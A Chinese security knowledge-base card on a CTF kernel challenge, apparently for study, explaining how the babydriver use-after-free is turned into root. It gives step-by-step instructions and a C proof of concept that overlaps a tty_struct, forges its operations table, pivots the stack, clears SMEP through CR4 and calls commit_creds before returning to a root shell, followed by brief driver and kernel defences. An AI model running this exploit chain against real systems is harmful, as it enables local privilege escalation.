---
id: binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop
title: babydriver 全局 buffer UAF 的控制流路线：ptmx tty_struct 重叠 + 用户态伪造 tty_operations + mov rsp,rax 栈迁移 + CR4 关 SMEP ret2usr
type: scenario
domain: binary
path: binary/pwn/kernel
technique: babydriver-uaf-tty-struct-ops-stack-pivot-smep-ret2usr
tags:
- kernel
- pwn
- uaf
- tty
- tty-struct
- rop
- smep
- ret2usr
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1031
  verified_at: '2026-12-10T07:33:03+08:00'
  notes: 已对照原文全文核对；抽核 img13/18/19/21/26/27/30/31 确认 ops@0x18、n_tty_write call [rax+0x38]、mov rsp,rax gadget、CR4=0x6f0、iretq 返回与双重 swapgs 崩溃现象；正文已修正 tty_struct 头 0x20 字节布局表述（magic+kref 共占首 qword）；内核溢出例题同链由既有 card 覆盖，未受影响；无 sources/URL/文章ID
url: /docs/binary/pwn/kernel/binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop/
draft: false
kb_aliases:
- babydriver tty 路线
- tty_struct UAF 劫持
- 伪造 tty_operations
- mov rsp, rax 栈迁移
- CR4 0x6f0 关 SMEP
- ret2usr commit_creds
- /dev/ptmx 0x2e0
---

## 一句话结论

babydriver 的 `release` 只 `kfree` 全局 `device_buf` 而不清空指针，双 open 后 `ioctl(0x10001, 0x2e0)` 把全局块调成 tty_struct 大小并 close 制造悬空指针，再 `open("/dev/ptmx")` 让内核分配的 `struct tty_struct`（0x2e0）复用该块；随后用仍打开的 fd 通过 `read`/`write` 把 tty_struct 的 `ops` 字段改成用户态伪造的 `tty_operations` 表，`write(fd3,...)` 经 `n_tty_write → tty->ops->write` 进入 ROP：`mov rsp, rax` 把栈迁到用户态伪表，`pop rdi; 0x6f0; mov cr4, rdi` 关闭 SMEP，ret2usr 执行 `commit_creds(prepare_kernel_cred(0))`，再 `swapgs; iretq` 返回用户态起 root shell。

## 原理

- **UAF 来源**：`babydev_struct.device_buf` 是全局指针，`open` 时 `kmalloc(0x40)`、`ioctl(0x10001, size)` 按用户大小重分配并更新全局指针、`release` 只 `kfree` 不置 NULL。打开 fd1/fd2 后，用 ioctl 把全局块改成目标大小并 close(fd1)：块被释放但全局指针仍悬空，fd2 的 read/write 仍走该指针。
- **tty_struct 复用**：`open("/dev/ptmx")` 会经 `tty_init_dev` 分配 `struct tty_struct`（0x2e0），与刚释放的同尺寸块重合。tty_struct 前 0x20 字节依次为 `magic`+`kref`（共占首个 8 字节）、`dev`、`driver`、`ops`（`ops` 位于 0x18），因此用 fd2 读出前 3 个 qword（0x18 字节）后把第 4 个 qword 改为用户态伪表地址，再将前 4 个 qword（0x20 字节，前 3 个为读出的原值）整体写回，就完成对 `ops` 指针的劫持。
- **控制流触发**：对 `/dev/ptmx` 执行 `write` 时，`n_tty_write` 最终调用 `tty->ops->write(tty, buf, count)`；此时 `rax` 指向伪造的 `tty_operations` 表起址，而该表位于用户态（可精确布置大量数据），正好可用于栈迁移。
- **栈迁移 + 关 SMEP**：用 `mov rsp, rax; dec ebx; ret`（教材中该地址为 `jmp` 到 `ret` 的衔接点，ROPgadget/ropper 不一定能直接搜出）把 rsp 迁到用户态伪表；伪表首段布置 `pop rdi; ret` → `0x6f0` → `mov cr4, rdi; pop rbp; ret`，向 CR4 写入 0x6f0（bit20=0）关闭 SMEP，使内核可执行用户态代码。
- **ret2usr 提权**：随后跳转到用户态 `privilege_escalate()`，在仍处于内核态的情况下执行 `commit_creds(prepare_kernel_cred(0))`（注意 v6.2 起 `prepare_kernel_cred(NULL)` 会 WARN 并返回 NULL，本题内核不受影响）。
- **返回用户态**：`swapgs; pop rbp; ret` 恢复用户 GS，`iretq; ret` 按栈上保存的 `user_cs/user_rflags/user_sp/user_ss` 返回用户态 `root_shell` 执行 `system("/bin/sh")`。文中强调：若提权后不经 swapgs/iretq 直接调用用户态函数，函数里的 `getuid()` 会再次 syscall，在入口再次 `swapgs` 造成 GS 双重交换而崩溃；所以要先完整返回用户态再起 shell。

## 触发条件

- 存在类似 babydriver 的字符设备模块：全局 buffer 指针、用户可控 ioctl 重分配大小、release 只 kfree 不清指针；普通用户可多次 open 且 /dev/ptmx 可访问。
- 启动参数无 KASLR（本例 `-append` 未加 kaslr）且内核无 KPTI（直接用 swapgs/iretq 返回）；开启 SMEP（`-cpu kvm64,+smep`）时需要先关 CR4 对应位。
- tty_struct 大小与可控的 kmalloc 尺寸匹配（本例 0x2e0），且内核未启用 `CONFIG_SLAB_FREELIST_RANDOM/HARDENED` 等使重叠不可预测的保护（老版本/CTF 内核）。

## 利用步骤

1. 分析驱动 fops：`/dev/babydev` 的 open/read/write/ioctl/release；确认 release 只 `kfree(device_buf)` 不清指针，ioctl `0x10001` 可按用户大小重分配。
2. `fd1=open("/dev/babydev")`、`fd2=open("/dev/babydev")`；`ioctl(fd1, 0x10001, 0x2e0)` 把全局块调成 tty_struct 大小；`close(fd1)` 释放后全局指针悬空。
3. `fd3=open("/dev/ptmx", O_RDWR|O_NOCTTY)`，内核分配 tty_struct 复用悬空块。
4. `read(fd2, fake_tty_struct, 0x18)` 读出 tty_struct 前 3 个 qword；`fake_tty_struct[3] = (uint64_t)fake_tty_operations`；`write(fd2, fake_tty_struct, 0x20)` 覆盖 tty_struct 的 ops 指针。
5. 在用户态布置 `fake_tty_operations`（ROP 链：关 SMEP → ret2usr privilege_escalate → swapgs/iretq → root_shell）。
6. `write(fd3, "evil", 4)` 触发 `n_tty_write → ops->write`，进入 ROP 完成提权并返回 root shell。

## PoC

伪表与覆盖（摘自文中 exp，gadget 地址为示例内核）：

```c
int fd1 = open("/dev/babydev", 2);
int fd2 = open("/dev/babydev", 2);
ioctl(fd1, 0x10001, 0x2e0);   // 调成 tty_struct 大小
close(fd1);                    // 释放但全局指针不清空
int fd3 = open("/dev/ptmx", O_RDWR|O_NOCTTY);  // tty_struct 复用

uint64_t fake_tty_struct[4] = {0};
babyread(fd2, fake_tty_struct, 3*8);
fake_tty_struct[3] = (uint64_t)fake_tty_operations;  // ops 指针 -> 用户态伪表
babywrite(fd2, fake_tty_struct, 4*8);

uint64_t fake_tty_operations[30] = {
    prdi_ret, 0x6f0, mov_cr4_rdi_p_ret, 0, ret, ret,
    prdi_ret, mov_rsp_rax_ret, (uint64_t)privilege_escalate,
    swapgs_p_ret, 0, iretq_ret, (uint64_t)root_shell,
    user_cs, user_rflags, user_sp, user_ss
};
write(fd3, "evil", 4);  // 触发 n_tty_write -> ops->write
```

`privilege_escalate()` 即 `commit_creds(prepare_kernel_cred(0));`，返回用户态后 `root_shell()` 检查 `getuid()==0` 再 `system("/bin/sh")`。

## 变体与关联

- **同一漏洞的数据路线**：不开控制流、改用 `ioctl(0x10001, 0xa8)` + fork 让 cred 复用并写零提权，见 [[binary-pwn-kernel-babydriver-cred-struct-uaf-hijack]]；本卡是其 tty_struct 控制流路线，触发细节（0x2e0 vs 0xa8、ptmx vs fork）与 sink（函数指针劫持 vs cred 数据）均不同。
- **栈迁移**：同类 `mov rsp, rax`/`add rsp` 迁移到用户态伪表的思路见 [[binary-pwn-kernel-stack-pivot-mov-esp-userland-fake-stack]]；n_tty_ops 全局函数表劫持见 [[binary-pwn-kernel-n-tty-ops-read-hijack-pt-regs-stack-migration]]。
- **SMEP 绕过**：CR4 写 0x6f0 关 SMEP 的通用 kernel ROP 见 [[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]；若目标开启 KPTI，则需改用 `swapgs_restore_regs_and_return_to_usermode` trampoline 返回。
- **边界**：KASLR 开启时需先泄露内核基址（如 kallsyms/栈返回地址）；SMAP 开启会使内核直接读用户态伪表受阻；新内核的 freelist 随机化/加固会让重叠不稳定。

## 检测与防御

- **驱动侧**：release 中 `kfree` 后必须把全局指针置 NULL 并做引用计数；ioctl 分配长度做上限校验；避免全局可变 buffer。
- **内核缓解**：开启 KASLR、SMEP、SMAP、KPTI、SLAB_FREELIST_RANDOM/HARDENED、`CONFIG_DEBUG_CREDENTIALS`；限制普通用户打开 ptmx/设备节点。
- **CTF/审计提示**：字符设备全局 buffer + 用户可控重分配 + release 不清空是经典 UAF 组合；能否用 tty_struct 重叠取决于目标 kmalloc 尺寸与加固配置。
